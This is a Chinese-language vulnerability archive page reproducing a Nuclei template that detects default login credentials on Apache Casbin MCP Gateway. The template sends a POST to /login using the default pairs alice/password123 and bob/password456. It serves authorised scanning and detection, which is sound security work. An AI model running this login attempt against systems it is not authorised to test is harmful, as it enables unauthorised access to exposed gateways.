---
title: 'apache-casbin-mcp-gateway-default-login: Apache Casbin MCP Gateway - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Casbin MCP Gateway
published: '2026-05-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-casbin-mcp-gateway-default-login.yaml
biupoc_url: https://poc.biu.life/ti/C9LyyZbqg48LShapFTfafuEbRbupD7iIkQFbpJIw-iElGJAr8MIw0jBXekL7vvJlmQ4-tBp4-v0f8wiX4absKrSBMGYgBmaMPDlQzLV2Dn9nHpbOsGNHoIZ_
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-casbin-mcp-gateway-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/16071
- https://s4e.io/tools/apache-casbin-mcp-gateway-default-login-detection-scanner
- https://cve.imfht.com/poc_detail/00cc07d77707373c1297c7798af429de573ab430
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/25215585968
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.3
- https://github.com/apache/casbin-mcp-gateway
- https://pentest-tools.com/vulnerabilities-exploits/apache-casbin-mcp-gateway-default-login_29270
---

# apache-casbin-mcp-gateway-default-login: Apache Casbin MCP Gateway - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C9LyyZbqg48LShapFTfafuEbRbupD7iIkQFbpJIw-iElGJAr8MIw0jBXekL7vvJlmQ4-tBp4-v0f8wiX4absKrSBMGYgBmaMPDlQzLV2Dn9nHpbOsGNHoIZ_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Casbin MCP Gateway
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

Apache Casbin MCP Gateway server default login credentials were discovered.

## PoC

```yaml
id: apache-casbin-mcp-gateway-default-login

info:
  name: Apache Casbin MCP Gateway - Default Login
  author: icarot
  severity: high
  description: |
    Apache Casbin MCP Gateway server default login credentials were discovered.
  reference:
    - https://github.com/apache/casbin-mcp-gateway
  metadata:
    max-request: 2
    vendor: apache
    product: casbin-mcp-gateway
  tags: apache,casbin-mcp-gateway,default-login

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - alice
        - bob
      password:
        - password123
        - password456

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: content_type
        words:
          - "application/json"

      - type: word
        part: body
        words:
          - '"token":'
          - '"user":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022071f13bac2989a38518e31d3cb0af6f25d66e517dcd71c36db89305d98e3dfd71022100ec4eb4c633cdf250fc8ada4a26bc7048701f4cd02ce7b7fc456fddf1cff20cf3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-casbin-mcp-gateway-default-login-apache-casbin-mcp-gateway-default-login.yaml`](../../pocs/2026/2026_apache-casbin-mcp-gateway-default-login-apache-casbin-mcp-gateway-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-casbin-mcp-gateway-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/16071
- https://s4e.io/tools/apache-casbin-mcp-gateway-default-login-detection-scanner
- https://cve.imfht.com/poc_detail/00cc07d77707373c1297c7798af429de573ab430
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/25215585968
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.3
- https://github.com/apache/casbin-mcp-gateway
- https://pentest-tools.com/vulnerabilities-exploits/apache-casbin-mcp-gateway-default-login_29270
